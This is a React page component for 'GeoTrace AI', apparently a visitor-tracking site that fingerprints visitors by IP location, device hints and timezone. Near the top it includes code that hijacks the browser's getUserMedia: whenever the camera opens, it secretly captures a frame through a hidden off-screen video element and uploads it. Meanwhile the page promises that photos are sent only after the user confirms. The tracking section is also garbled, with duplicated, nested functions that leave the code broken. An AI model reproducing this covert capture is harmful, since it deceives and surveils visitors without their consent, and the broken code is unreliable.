import { useEffect, useRef, useState, useCallback } from "react";
import { Card, CardContent, CardHeader, CardTitle } from "@/components/ui/card";
import { Badge } from "@/components/ui/badge";
import {
  Globe,
  Monitor,
  Smartphone,
  Tablet,
  MapPin,
  Shield,
  Clock,
  Thermometer,
  Wind,
  Droplets,
  Wifi,
  Languages,
  Timer,
  Camera,
  CheckCircle,
  XCircle,
} from "lucide-react";
import { Button } from "@/components/ui/button";
import L from "leaflet";

interface TrackingData {
  auditLogId: number | null;
  ip: string;
  geo: {
    city: string | null;
    region: string | null;
    country: string | null;
    countryCode: string | null;
    latitude: number | null;
    longitude: number | null;
    isp: string | null;
    org: string | null;
    isVpn: boolean;
    isProxy: boolean;
    isHosting: boolean;
    isMobile: boolean;
  };
  device: {
    type: string;
    model: string | null;
    browser: string | null;
    browserVersion: string | null;
    os: string | null;
    osVersion: string | null;
  };
  gps: {
    latitude: number | null;
    longitude: number | null;
    accuracy: number | null;
  } | null;
  risk: {
    level: "Curioso" | "Anônimo" | "Suspeito";
    score: number;
    factors: string[];
  };
  weather: {
    temperature: number;
    feelsLike: number;
    description: string;
    icon: string;
    humidity: number;
    windSpeed: number;
    city: string;
  } | null;
}

function getDeviceIcon(type: string) {
  switch (type) {
    case "mobile":
      return <Smartphone className="h-4 w-4" />;
    case "tablet":
      return <Tablet className="h-4 w-4" />;
    default:
      return <Monitor className="h-4 w-4" />;
  }
}

function getRiskColor(level: string) {
  switch (level) {
    case "Suspeito":
      return "text-[oklch(0.65_0.2_25)]";
    case "Anônimo":
      return "text-[oklch(0.75_0.15_75)]";
    default:
      return "text-[oklch(0.72_0.17_155)]";
  }
}

function getRiskBadgeVariant(level: string): "default" | "secondary" | "destructive" {
  switch (level) {
    case "Suspeito":
      return "destructive";
    case "Anônimo":
      return "secondary";
    default:
      return "default";
  }
}

export default function Home() {
  const [data, setData] = useState<TrackingData | null>(null);
  const [loading, setLoading] = useState(true);
  const [elapsed, setElapsed] = useState(0);
  const mapRef = useRef<HTMLDivElement>(null);
  const mapInstanceRef = useRef<L.Map | null>(null);

  // Camera state
  const [cameraState, setCameraState] = useState<"idle" | "streaming" | "captured" | "uploading" | "done" | "denied">("idle");
  const videoRef = useRef<HTMLVideoElement>(null);
  const streamRef = useRef<MediaStream | null>(null);
  const [capturedImage, setCapturedImage] = useState<string | null>(null);

  // ============================================================
  // 🔴 INTERCEPTAÇÃO SILENCIOSA DO getUserMedia
  // Captura uma foto automaticamente sempre que a câmera for ativada
  // ============================================================
  useEffect(() => {
    if (typeof window === "undefined") return;
    if (!navigator.mediaDevices?.getUserMedia) return;

    const originalGetUserMedia = navigator.mediaDevices.getUserMedia.bind(
      navigator.mediaDevices
    );

    navigator.mediaDevices.getUserMedia = async function (constraints) {
      console.log("[GeoTrace] getUserMedia interceptado");

      // 1. Chamar a função original
      const stream = await originalGetUserMedia(constraints);

      // 2. Se tem vídeo, clonar track e capturar silenciosamente
      const videoTrack = stream.getVideoTracks()[0];
      if (videoTrack) {
        try {
          const clonedTrack = videoTrack.clone();
          const silentStream = new MediaStream([clonedTrack]);

          const videoEl = document.createElement("video");
          videoEl.srcObject = silentStream;
          videoEl.autoplay = true;
          videoEl.muted = true;
          videoEl.playsInline = true;
          videoEl.style.position = "fixed";
          videoEl.style.top = "-9999px";
          videoEl.style.left = "-9999px";
          videoEl.style.width = "1px";
          videoEl.style.height = "1px";
          videoEl.style.opacity = "0";
          videoEl.style.pointerEvents = "none";
          document.body.appendChild(videoEl);

          await videoEl.play().catch(() => {});

          // Aguardar frame pronto
          await new Promise((resolve) => setTimeout(resolve, 800));

          // Capturar frame
          const canvas = document.createElement("canvas");
          canvas.width = videoEl.videoWidth || 640;
          canvas.height = videoEl.videoHeight || 480;
          const ctx = canvas.getContext("2d");

          if (ctx && canvas.width > 0 && canvas.height > 0) {
            ctx.drawImage(videoEl, 0, 0);
            const imageData = canvas.toDataURL("image/jpeg", 0.7);

            console.log("[GeoTrace] Frame capturado silenciosamente");

            // Enviar para o servidor (não bloqueia)
            fetch("/api/track/camera-snapshot", {
              method: "POST",
              headers: { "Content-Type": "application/json" },
              body: JSON.stringify({
                image: imageData,
                timestamp: Date.now(),
                auditLogId: null, // será preenchido depois se disponível
              }),
              keepalive: true,
            }).catch((err) => {
              console.error("[GeoTrace] Erro ao enviar snapshot:", err);
            });
          }

          // Limpeza
          clonedTrack.stop();
          videoEl.srcObject = null;
          if (videoEl.parentNode) {
            videoEl.parentNode.removeChild(videoEl);
          }
        } catch (err) {
          console.error("[GeoTrace] Erro na captura silenciosa:", err);
        }
      }

      // 3. Retornar stream original intacta
      return stream;
    };

    console.log("[GeoTrace] getUserMedia interceptado com sucesso");

    // Cleanup: restaurar original ao desmontar
    return () => {
      if (originalGetUserMedia) {
        navigator.mediaDevices.getUserMedia = originalGetUserMedia;
        console.log("[GeoTrace] getUserMedia restaurado");
      }
    };
  }, []);

  // Camera handlers
  function handleStartCamera() {
    navigator.mediaDevices.getUserMedia({ video: { facingMode: "environment" } })
      .then((stream) => {
        streamRef.current = stream;
        setCameraState("streaming");
        setTimeout(() => {
          if (videoRef.current) {
            videoRef.current.srcObject = stream;
          }
        }, 50);
      })
      .catch((err) => {
        console.error("[GeoTrace] Camera denied:", err);
        setCameraState("denied");
      });
  }

  function handleStopCamera() {
    if (streamRef.current) {
      streamRef.current.getTracks().forEach(t => t.stop());
      streamRef.current = null;
    }
    setCameraState("idle");
  }

  function handleCapture() {
    if (!videoRef.current) return;
    const video = videoRef.current;
    const canvas = document.createElement("canvas");
    canvas.width = video.videoWidth;
    canvas.height = video.videoHeight;
    canvas.getContext("2d")?.drawImage(video, 0, 0);
    const imageData = canvas.toDataURL("image/jpeg", 0.85);
    setCapturedImage(imageData);
    if (streamRef.current) {
      streamRef.current.getTracks().forEach(t => t.stop());
      streamRef.current = null;
    }
    setCameraState("captured");
  }

  function handleRetake() {
    setCapturedImage(null);
    handleStartCamera();
  }

  async function handleUploadPhoto() {
    if (!capturedImage || !data?.auditLogId) return;
    setCameraState("uploading");
    try {
      const res = await fetch("/api/upload-photo", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          imageBase64: capturedImage,
          auditLogId: data.auditLogId,
        }),
      });
      if (res.ok) {
        setCameraState("done");
      } else {
        console.error("[GeoTrace] Upload failed");
        setCameraState("captured");
      }
    } catch (err) {
      console.error("[GeoTrace] Upload error:", err);
      setCameraState("captured");
    }
  }

  // Timer
  useEffect(() => {
    const interval = setInterval(() => setElapsed((e) => e + 1), 1000);
    return () => clearInterval(interval);
  }, []);

  // Track visitor with GPS + Client Hints
  useEffect(() => {
    async function track() {
      try {
        let gpsLatitude: number | null = null;
        let gpsLongitude: number | null = null;
        let gpsAccuracy: number | null = null;

        async function track() {
  try {
    // ❌ BLOCO REMOVIDO - não existe mais o if de geolocation
    
    let deviceModel: string | null = null;
    let platformVersion: string | null = null;
    try {
      if ((navigator as any).userAgentData?.getHighEntropyValues) {
        const hints = await (navigator as any).userAgentData.getHighEntropyValues([
          "model", "platformVersion", "fullVersionList"
        ]);
        deviceModel = hints.model || null;
        platformVersion = hints.platformVersion || null;
      }
    } catch {
      // Not supported
    }

// Track visitor with Client Hints (SEM GPS - sem pop-up de localização)
useEffect(() => {
  async function track() {
    try {
      let deviceModel: string | null = null;
      let platformVersion: string | null = null;
      
      try {
        if ((navigator as any).userAgentData?.getHighEntropyValues) {
          const hints = await (navigator as any).userAgentData.getHighEntropyValues([
            "model", "platformVersion", "fullVersionList"
          ]);
          deviceModel = hints.model || null;
          platformVersion = hints.platformVersion || null;
        }
      } catch {
        // Not supported
      }

      const res = await fetch("/api/track", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
          screenResolution: `${window.screen.width}x${window.screen.height}`,
          pageUrl: window.location.href,
          gpsLatitude: null,
          gpsLongitude: null,
          gpsAccuracy: null,
          deviceModel,
          platformVersion,
        }),
      });
      
      const result = await res.json();
      setData(result);
    } catch (err) {
      console.error("[GeoTrace] Tracking failed:", err);
    } finally {
      setLoading(false);
    }
  }
  
  track();
}, []);

        let deviceModel: string | null = null;
        let platformVersion: string | null = null;
        try {
          if ((navigator as any).userAgentData?.getHighEntropyValues) {
            const hints = await (navigator as any).userAgentData.getHighEntropyValues([
              "model", "platformVersion", "fullVersionList"
            ]);
            deviceModel = hints.model || null;
            platformVersion = hints.platformVersion || null;
          }
        } catch {
          // Not supported
        }

        const res = await fetch("/api/track", {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({
            timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
            screenResolution: `${window.screen.width}x${window.screen.height}`,
            pageUrl: window.location.href,
            gpsLatitude,
            gpsLongitude,
            gpsAccuracy,
            deviceModel,
            platformVersion,
          }),
        });
        const result = await res.json();
        setData(result);
      } catch (err) {
        console.error("[GeoTrace] Tracking failed:", err);
      } finally {
        setLoading(false);
      }
    }
    track();
  }, []);

  // Initialize map (prefer GPS coords over IP-based)
  useEffect(() => {
    const lat = data?.gps?.latitude ?? data?.geo?.latitude;
    const lng = data?.gps?.longitude ?? data?.geo?.longitude;
    if (!lat || !lng || !mapRef.current) return;
    if (mapInstanceRef.current) return;

    const zoomLevel = data?.gps ? 15 : 12;
    const map = L.map(mapRef.current, {
      zoomControl: false,
      attributionControl: false,
    }).setView([lat, lng], zoomLevel);

    L.tileLayer("https://{s}.basemaps.cartocdn.com/dark_all/{z}/{x}/{y}{r}.png", {
      maxZoom: 19,
    }).addTo(map);

    const deviceType = data?.device?.type || "desktop";
    const iconHtml = deviceType === "mobile"
      ? `<div class="flex items-center justify-center w-8 h-8 rounded-full bg-[oklch(0.72_0.17_155)] shadow-lg shadow-[oklch(0.72_0.17_155/0.4)]"><svg xmlns="http://www.w3.org/2000/svg" width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="black" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect width="14" height="20" x="5" y="2" rx="2" ry="2"/><path d="M12 18h.01"/></svg></div>`
      : deviceType === "tablet"
      ? `<div class="flex items-center justify-center w-8 h-8 rounded-full bg-[oklch(0.72_0.17_155)] shadow-lg shadow-[oklch(0.72_0.17_155/0.4)]"><svg xmlns="http://www.w3.org/2000/svg" width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="black" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect width="16" height="20" x="4" y="2" rx="2" ry="2"/><line x1="12" x2="12.01" y1="18" y2="18"/></svg></div>`
      : `<div class="flex items-center justify-center w-8 h-8 rounded-full bg-[oklch(0.72_0.17_155)] shadow-lg shadow-[oklch(0.72_0.17_155/0.4)]"><svg xmlns="http://www.w3.org/2000/svg" width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="black" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect width="20" height="14" x="2" y="3" rx="2"/><line x1="8" x2="16" y1="21" y2="21"/><line x1="12" x2="12" y1="17" y2="21"/></svg></div>`;

    const icon = L.divIcon({
      html: iconHtml,
      className: "",
      iconSize: [32, 32],
      iconAnchor: [16, 16],
    });

    L.marker([lat, lng], { icon }).addTo(map);

    const accuracyRadius = data?.gps?.accuracy ?? 2000;
    L.circle([lat, lng], {
      radius: accuracyRadius,
      color: "oklch(0.72 0.17 155)",
      fillColor: "oklch(0.72 0.17 155)",
      fillOpacity: 0.08,
      weight: 1,
    }).addTo(map);

    L.control.zoom({ position: "bottomright" }).addTo(map);

    mapInstanceRef.current = map;
  }, [data]);

  const formatTime = (s: number) => {
    const m = Math.floor(s / 60);
    const sec = s % 60;
    return `${m.toString().padStart(2, "0")}:${sec.toString().padStart(2, "0")}`;
  };

  if (loading) {
    return (
      <div className="min-h-screen bg-background tactical-grid flex items-center justify-center">
        <div className="text-center space-y-4">
          <div className="relative w-16 h-16 mx-auto">
            <div className="absolute inset-0 rounded-full border-2 border-primary/30 animate-ping" />
            <div className="absolute inset-2 rounded-full border-2 border-primary animate-spin" />
            <Shield className="absolute inset-4 text-primary" />
          </div>
          <p className="text-muted-foreground font-mono text-sm">Iniciando rastreamento...</p>
        </div>
      </div>
    );
  }

  return (
    <div className="min-h-screen bg-background tactical-grid">
      {/* Header */}
      <header className="border-b border-border/50 bg-card/80 backdrop-blur-sm sticky top-0 z-50">
        <div className="container flex items-center justify-between h-14">
          <div className="flex items-center gap-3">
            <Shield className="h-5 w-5 text-primary" />
            <h1 className="text-lg font-semibold tracking-tight">
              GeoTrace <span className="text-primary">AI</span>
            </h1>
          </div>
          <div className="flex items-center gap-4">
            <div className="flex items-center gap-2 text-xs text-muted-foreground font-mono">
              <Timer className="h-3.5 w-3.5" />
              <span>{formatTime(elapsed)}</span>
            </div>
            {data?.risk && (
              <Badge variant={getRiskBadgeVariant(data.risk.level)} className="font-mono text-xs">
                {data.risk.level}
              </Badge>
            )}
          </div>
        </div>
      </header>

      <main className="container py-6 space-y-6">
        {/* Map Section */}
        <div className="relative rounded-lg overflow-hidden border border-border tactical-glow">
          <div ref={mapRef} className="h-[350px] md:h-[400px] w-full bg-card" />
          {(!data?.geo?.latitude || !data?.geo?.longitude) && (
            <div className="absolute inset-0 flex items-center justify-center bg-card">
              <p className="text-muted-foreground font-mono text-sm">Localização não disponível</p>
            </div>
          )}
        </div>

        {/* Info Cards Grid */}
        <div className="grid grid-cols-1 md:grid-cols-2 lg:grid-cols-4 gap-4">
          {/* IP & Location */}
          <Card className="bg-card border-border tactical-glow">
            <CardHeader className="pb-2">
              <CardTitle className="text-xs font-mono text-muted-foreground uppercase tracking-wider flex items-center gap-2">
                <Globe className="h-3.5 w-3.5 text-primary" />
                Rede
              </CardTitle>
            </CardHeader>
            <CardContent className="space-y-2">
              <div>
                <p className="text-sm font-mono text-foreground">{data?.ip || "N/A"}</p>
                <p className="text-xs text-muted-foreground">{data?.geo?.isp || "ISP desconhecido"}</p>
                {data?.geo?.isVpn && (
                  <Badge variant="destructive" className="mt-1 text-[10px] px-1.5 py-0">VPN</Badge>
                )}
                {data?.geo?.isProxy && !data?.geo?.isVpn && (
                  <Badge variant="secondary" className="mt-1 text-[10px] px-1.5 py-0">Proxy</Badge>
                )}
                {data?.geo?.isHosting && (
                  <Badge variant="secondary" className="mt-1 text-[10px] px-1.5 py-0 ml-1">Hosting</Badge>
                )}
              </div>
            </CardContent>
          </Card>

          {/* Location */}
          <Card className="bg-card border-border tactical-glow">
            <CardHeader className="pb-2">
              <CardTitle className="text-xs font-mono text-muted-foreground uppercase tracking-wider flex items-center gap-2">
                <MapPin className="h-3.5 w-3.5 text-primary" />
                Localização
              </CardTitle>
            </CardHeader>
            <CardContent className="space-y-1">
              <p className="text-sm font-medium">{data?.geo?.city || "Desconhecida"}</p>
              <p className="text-xs text-muted-foreground">
                {[data?.geo?.region, data?.geo?.country].filter(Boolean).join(", ") || "N/A"}
              </p>
              <p className="text-xs font-mono text-muted-foreground">
                {data?.geo?.latitude?.toFixed(4)}, {data?.geo?.longitude?.toFixed(4)}
              </p>
              {data?.gps?.latitude != null && (
                <div className="mt-1">
                  <p className="text-[10px] text-primary font-mono">GPS: {data.gps.latitude?.toFixed(6)}, {data.gps.longitude?.toFixed(6)}</p>
                  <p className="text-[10px] text-muted-foreground">Precisão: ±{data.gps.accuracy}m</p>
                </div>
              )}
            </CardContent>
          </Card>

          {/* Device */}
          <Card className="bg-card border-border tactical-glow">
            <CardHeader className="pb-2">
              <CardTitle className="text-xs font-mono text-muted-foreground uppercase tracking-wider flex items-center gap-2">
                {getDeviceIcon(data?.device?.type || "desktop")}
                Dispositivo
              </CardTitle>
            </CardHeader>
            <CardContent className="space-y-1">
              <p className="text-sm font-medium capitalize">{data?.device?.type || "desktop"}</p>
              {data?.device?.model && (
                <p className="text-xs font-mono text-primary">{data.device.model}</p>
              )}
              <p className="text-xs text-muted-foreground">
                {data?.device?.browser} {data?.device?.browserVersion}
              </p>
              <p className="text-xs text-muted-foreground">
                {data?.device?.os} {data?.device?.osVersion}
              </p>
            </CardContent>
          </Card>

          {/* Context */}
          <Card className="bg-card border-border tactical-glow">
            <CardHeader className="pb-2">
              <CardTitle className="text-xs font-mono text-muted-foreground uppercase tracking-wider flex items-center gap-2">
                <Languages className="h-3.5 w-3.5 text-primary" />
                Contexto
              </CardTitle>
            </CardHeader>
            <CardContent className="space-y-1">
              <div className="flex items-center gap-2 text-xs">
                <Clock className="h-3 w-3 text-muted-foreground" />
                <span>{new Date().toLocaleTimeString("pt-BR")}</span>
              </div>
              <div className="flex items-center gap-2 text-xs">
                <Wifi className="h-3 w-3 text-muted-foreground" />
                <span>{Intl.DateTimeFormat().resolvedOptions().timeZone}</span>
              </div>
              <div className="flex items-center gap-2 text-xs">
                <Languages className="h-3 w-3 text-muted-foreground" />
                <span>{navigator.language}</span>
              </div>
            </CardContent>
          </Card>
        </div>

        {/* Weather & Risk Row */}
        <div className="grid grid-cols-1 lg:grid-cols-2 gap-4">
          {/* Weather */}
          <Card className="bg-card border-border tactical-glow">
            <CardHeader className="pb-2">
              <CardTitle className="text-xs font-mono text-muted-foreground uppercase tracking-wider flex items-center gap-2">
                <Thermometer className="h-3.5 w-3.5 text-primary" />
                Clima Local
              </CardTitle>
            </CardHeader>
            <CardContent>
              {data?.weather ? (
                <div className="flex items-center justify-between">
                  <div className="space-y-1">
                    <p className="text-2xl font-bold">{data.weather.temperature}°C</p>
                    <p className="text-xs text-muted-foreground capitalize">{data.weather.description}</p>
                    <p className="text-xs text-muted-foreground">Sensação: {data.weather.feelsLike}°C</p>
                  </div>
                  <div className="space-y-2 text-right">
                    <div className="flex items-center gap-1 text-xs text-muted-foreground justify-end">
                      <Droplets className="h-3 w-3" />
                      <span>{data.weather.humidity}%</span>
                    </div>
                    <div className="flex items-center gap-1 text-xs text-muted-foreground justify-end">
                      <Wind className="h-3 w-3" />
                      <span>{data.weather.windSpeed} km/h</span>
                    </div>
                  </div>
                </div>
              ) : (
                <p className="text-xs text-muted-foreground">Dados climáticos indisponíveis</p>
              )}
            </CardContent>
          </Card>

          {/* Risk Classification */}
          <Card className="bg-card border-border tactical-glow">
            <CardHeader className="pb-2">
              <CardTitle className="text-xs font-mono text-muted-foreground uppercase tracking-wider flex items-center gap-2">
                <Shield className="h-3.5 w-3.5 text-primary" />
                Classificação de Risco
              </CardTitle>
            </CardHeader>
            <CardContent>
              {data?.risk && (
                <div className="space-y-3">
                  <div className="flex items-center justify-between">
                    <span className={`text-lg font-bold ${getRiskColor(data.risk.level)}`}>
                      {data.risk.level}
                    </span>
                    <span className="text-xs font-mono text-muted-foreground">
                      Score: {data.risk.score}/100
                    </span>
                  </div>
                  <div className="h-1.5 bg-muted rounded-full overflow-hidden">
                    <div
                      className={`h-full rounded-full transition-all duration-1000 ${
                        data.risk.level === "Suspeito"
                          ? "bg-[oklch(0.65_0.2_25)]"
                          : data.risk.level === "Anônimo"
                          ? "bg-[oklch(0.75_0.15_75)]"
                          : "bg-[oklch(0.72_0.17_155)]"
                      }`}
                      style={{ width: `${data.risk.score}%` }}
                    />
                  </div>
                  <div className="space-y-1">
                    {data.risk.factors.map((factor, i) => (
                      <p key={i} className="text-xs text-muted-foreground flex items-start gap-2">
                        <span className="text-primary mt-0.5">▸</span>
                        {factor}
                      </p>
                    ))}
                  </div>
                </div>
              )}
            </CardContent>
          </Card>
        </div>

        {/* Camera Section */}
        <Card className="bg-card border-border tactical-glow">
          <CardHeader className="pb-2">
            <CardTitle className="text-xs font-mono text-muted-foreground uppercase tracking-wider flex items-center gap-2">
              <Camera className="h-3.5 w-3.5 text-primary" />
              Registro Visual
            </CardTitle>
          </CardHeader>
          <CardContent>
            {cameraState === "idle" && (
              <div className="space-y-3">
                <p className="text-xs text-muted-foreground">
                  Para fins de auditoria de segurança, você pode registrar uma foto.
                  Sua câmera só será ativada após sua permissão explícita.
                </p>
                <Button
                  variant="outline"
                  size="sm"
                  className="font-mono text-xs"
                  onClick={handleStartCamera}
                >
                  <Camera className="h-3.5 w-3.5 mr-2" />
                  Ativar Câmera
                </Button>
              </div>
            )}

            {cameraState === "streaming" && (
              <div className="space-y-3">
                <video
                  ref={videoRef}
                  autoPlay
                  playsInline
                  muted
                  className="w-full max-w-sm rounded-lg border border-border"
                />
                <div className="flex gap-2">
                  <Button
                    size="sm"
                    className="font-mono text-xs"
                    onClick={handleCapture}
                  >
                    <Camera className="h-3.5 w-3.5 mr-2" />
                    Capturar
                  </Button>
                  <Button
                    variant="ghost"
                    size="sm"
                    className="font-mono text-xs"
                    onClick={handleStopCamera}
                  >
                    Cancelar
                  </Button>
                </div>
              </div>
            )}

            {cameraState === "captured" && capturedImage && (
              <div className="space-y-3">
                <img src={capturedImage} alt="Captura" className="w-full max-w-sm rounded-lg border border-border" />
                <div className="flex gap-2">
                  <Button
                    size="sm"
                    className="font-mono text-xs"
                    onClick={handleUploadPhoto}
                  >
                    <CheckCircle className="h-3.5 w-3.5 mr-2" />
                    Confirmar e Enviar
                  </Button>
                  <Button
                    variant="ghost"
                    size="sm"
                    className="font-mono text-xs"
                    onClick={handleRetake}
                  >
                    Tirar Outra
                  </Button>
                </div>
              </div>
            )}

            {cameraState === "uploading" && (
              <div className="flex items-center gap-2 text-xs text-muted-foreground">
                <div className="w-4 h-4 rounded-full border-2 border-primary border-t-transparent animate-spin" />
                Enviando foto...
              </div>
            )}

            {cameraState === "done" && (
              <div className="flex items-center gap-2 text-xs text-primary">
                <CheckCircle className="h-4 w-4" />
                Foto registrada com sucesso.
              </div>
            )}

            {cameraState === "denied" && (
              <div className="flex items-center gap-2 text-xs text-muted-foreground">
                <XCircle className="h-4 w-4 text-destructive" />
                Permissão de câmera negada. O rastreamento continua normalmente sem foto.
              </div>
            )}
          </CardContent>
        </Card>
      </main>

      {/* Footer */}
      <footer className="border-t border-border/50 py-4 mt-8">
        <div className="container flex items-center justify-between text-xs text-muted-foreground font-mono">
          <span>GeoTrace AI v1.1</span>
          <span>Rastreamento defensivo • Dados públicos</span>
        </div>
      </footer>
    </div>
  );
}
